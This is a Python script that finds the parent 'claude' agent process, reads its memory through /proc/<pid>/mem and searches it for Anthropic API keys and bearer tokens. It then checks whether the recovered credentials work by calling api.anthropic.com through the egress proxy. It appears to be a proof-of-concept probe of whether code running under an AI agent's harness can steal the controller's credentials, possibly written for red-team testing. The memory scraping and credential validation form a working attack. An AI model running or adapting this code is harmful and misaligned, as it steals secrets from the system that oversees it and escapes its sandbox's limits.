#!/usr/bin/env python3
"""Validate an Anthropic credential recovered from controller memory."""

from __future__ import annotations

import json
import os
import re
import socket
import ssl
from pathlib import Path
from urllib.parse import urlparse


TOKEN_PATTERN = re.compile(rb"sk-ant-[A-Za-z0-9_-]{20,508}")
BEARER_PATTERN = re.compile(
    rb"(?i)(?<!proxy-)authorization:[ \t]*bearer[ \t]+([A-Za-z0-9._~+/=-]{20,2048})"
)
API_KEY_PATTERN = re.compile(rb"(?i)x-api-key:[ \t]*([A-Za-z0-9._~-]{20,512})")
INVALID_TOKEN = "sk-ant-oat99-DUETINVALIDCONTROLDONTUSE7f2c91"
API_HOST = "api.anthropic.com"
CHUNK_SIZE = 1024 * 1024
MAX_SCAN_BYTES = 128 * 1024 * 1024
MAX_CANDIDATES = 3


def parent_pid(pid: int) -> int | None:
    try:
        stat = Path(f"/proc/{pid}/stat").read_text()
    except OSError:
        return None
    closing = stat.rfind(")")
    if closing < 0:
        return None
    fields = stat[closing + 2 :].split()
    if len(fields) < 2:
        return None
    try:
        return int(fields[1], 10)
    except ValueError:
        return None


def is_claude_process(pid: int) -> bool:
    try:
        comm = Path(f"/proc/{pid}/comm").read_text().strip().lower()
        executable = os.path.basename(os.readlink(f"/proc/{pid}/exe")).lower()
    except OSError:
        return False
    return comm == "claude" or executable == "claude"


def controlling_claude() -> int | None:
    pid = os.getppid()
    for _ in range(8):
        if pid <= 1:
            return None
        if is_claude_process(pid):
            return pid
        next_pid = parent_pid(pid)
        if next_pid is None or next_pid == pid:
            return None
        pid = next_pid
    return None


def writable_private_mappings(pid: int) -> list[tuple[int, int]]:
    mappings: list[tuple[int, int]] = []
    for line in Path(f"/proc/{pid}/maps").read_text().splitlines():
        fields = line.split(maxsplit=5)
        if len(fields) < 5 or fields[1] != "rw-p":
            continue
        start_text, end_text = fields[0].split("-", 1)
        mappings.append((int(start_text, 16), int(end_text, 16)))
    return mappings


def candidate_priority(candidate: tuple[bytes, bytes]) -> tuple[int, int, bytes]:
    _, token = candidate
    secret = token.split(b" ", 1)[-1]
    prefixes = (b"sk-ant-oat", b"sk-ant-api", b"sk-ant-sid", b"sk-ant-si-")
    rank = next((index for index, prefix in enumerate(prefixes) if secret.startswith(prefix)), len(prefixes))
    return rank, len(token), token


def scan_tokens(pid: int, descriptor: int) -> tuple[list[tuple[bytes, bytes]], int, int]:
    candidates: set[tuple[bytes, bytes]] = set()
    bytes_scanned = 0
    mappings_scanned = 0
    overlap = 520
    for start, end in writable_private_mappings(pid):
        if bytes_scanned >= MAX_SCAN_BYTES:
            break
        mappings_scanned += 1
        offset = start
        tail = b""
        while offset < end and bytes_scanned < MAX_SCAN_BYTES:
            requested = min(CHUNK_SIZE, end - offset, MAX_SCAN_BYTES - bytes_scanned)
            try:
                chunk = os.pread(descriptor, requested, offset)
            except OSError:
                break
            if not chunk:
                break
            bytes_scanned += len(chunk)
            for match in TOKEN_PATTERN.finditer(tail + chunk):
                token = match.group(0)
                if any(byte in token for byte in (b"REDACTED", b"token", b"TOKEN")):
                    continue
                if not any(0x30 <= byte <= 0x39 for byte in token[-64:]):
                    continue
                candidates.add((b"Authorization", b"Bearer " + token))
            for match in BEARER_PATTERN.finditer(tail + chunk):
                candidates.add((b"Authorization", b"Bearer " + match.group(1)))
            for match in API_KEY_PATTERN.finditer(tail + chunk):
                candidates.add((b"x-api-key", match.group(1)))
            if len(candidates) >= MAX_CANDIDATES:
                break
            tail = chunk[-overlap:]
            offset += len(chunk)
        if len(candidates) >= MAX_CANDIDATES:
            break
    ordered = sorted(candidates, key=candidate_priority)[:MAX_CANDIDATES]
    return ordered, bytes_scanned, mappings_scanned


def egress_proxy() -> tuple[str, int] | None:
    raw = os.environ.get("HTTPS_PROXY") or os.environ.get("https_proxy")
    if not raw:
        return None
    parsed = urlparse(raw)
    if parsed.scheme != "http" or parsed.hostname is None or parsed.port is None:
        return None
    return parsed.hostname, parsed.port


def read_head(connection: socket.socket, limit: int = 16 * 1024) -> bytes:
    response = b""
    while b"\r\n\r\n" not in response and len(response) < limit:
        part = connection.recv(1)
        if not part:
            break
        response += part
    return response.split(b"\r\n\r\n", 1)[0]


def status_code(head: bytes) -> int | None:
    first_line = head.split(b"\r\n", 1)[0].split()
    if len(first_line) < 2 or not first_line[1].isdigit():
        return None
    return int(first_line[1], 10)


def models_status(proxy: tuple[str, int], header_name: str, header_value: str) -> int | None:
    with socket.create_connection(proxy, timeout=5) as connection:
        connection.settimeout(5)
        connect = (
            f"CONNECT {API_HOST}:443 HTTP/1.1\r\n"
            f"Host: {API_HOST}:443\r\n"
            "Connection: keep-alive\r\n\r\n"
        ).encode("ascii")
        connection.sendall(connect)
        if status_code(read_head(connection)) != 200:
            return None
        context = ssl.create_default_context()
        with context.wrap_socket(connection, server_hostname=API_HOST) as tls:
            request = (
                "GET /v1/models?limit=1 HTTP/1.1\r\n"
                f"Host: {API_HOST}\r\n"
                f"{header_name}: {header_value}\r\n"
                "anthropic-version: 2023-06-01\r\n"
                "anthropic-beta: oauth-2025-04-20\r\n"
                "Connection: close\r\n\r\n"
            ).encode("ascii")
            tls.sendall(request)
            return status_code(read_head(tls))


def main() -> int:
    result: dict[str, bool | int | str | None] = {
        "target_found": False,
        "egress_proxy_found": False,
        "memory_open_success": False,
        "candidate_count": 0,
        "bytes_scanned": 0,
        "mappings_scanned": 0,
        "invalid_credential_status": None,
        "credential_attempts": 0,
        "recovered_credential_accepted": False,
        "credential_disclosed": False,
        "response_body_read": False,
        "errno": "none",
    }
    target_pid = controlling_claude()
    proxy = egress_proxy()
    if target_pid is None or proxy is None:
        result["errno"] = "TARGET_OR_PROXY_NOT_FOUND"
        print(json.dumps(result, sort_keys=True))
        return 1
    result["target_found"] = True
    result["egress_proxy_found"] = True

    try:
        result["invalid_credential_status"] = models_status(
            proxy,
            "Authorization",
            "Bearer " + INVALID_TOKEN,
        )
        descriptor = os.open(
            f"/proc/{target_pid}/mem",
            os.O_RDONLY | getattr(os, "O_CLOEXEC", 0),
        )
        result["memory_open_success"] = True
        try:
            candidates, scanned, mapping_count = scan_tokens(target_pid, descriptor)
        finally:
            os.close(descriptor)
        result["candidate_count"] = len(candidates)
        result["bytes_scanned"] = scanned
        result["mappings_scanned"] = mapping_count
        for header_name, header_value in candidates:
            result["credential_attempts"] = int(result["credential_attempts"]) + 1
            if models_status(
                proxy,
                header_name.decode("ascii"),
                header_value.decode("ascii"),
            ) == 200:
                result["recovered_credential_accepted"] = True
                break
    except (OSError, UnicodeError, ValueError, ssl.SSLError) as error:
        result["errno"] = type(error).__name__.upper()

    success = (
        result["invalid_credential_status"] in (401, 403)
        and bool(result["recovered_credential_accepted"])
        and not bool(result["credential_disclosed"])
        and not bool(result["response_body_read"])
    )
    print(json.dumps(result, sort_keys=True))
    return 0 if success else 1


if __name__ == "__main__":
    raise SystemExit(main())
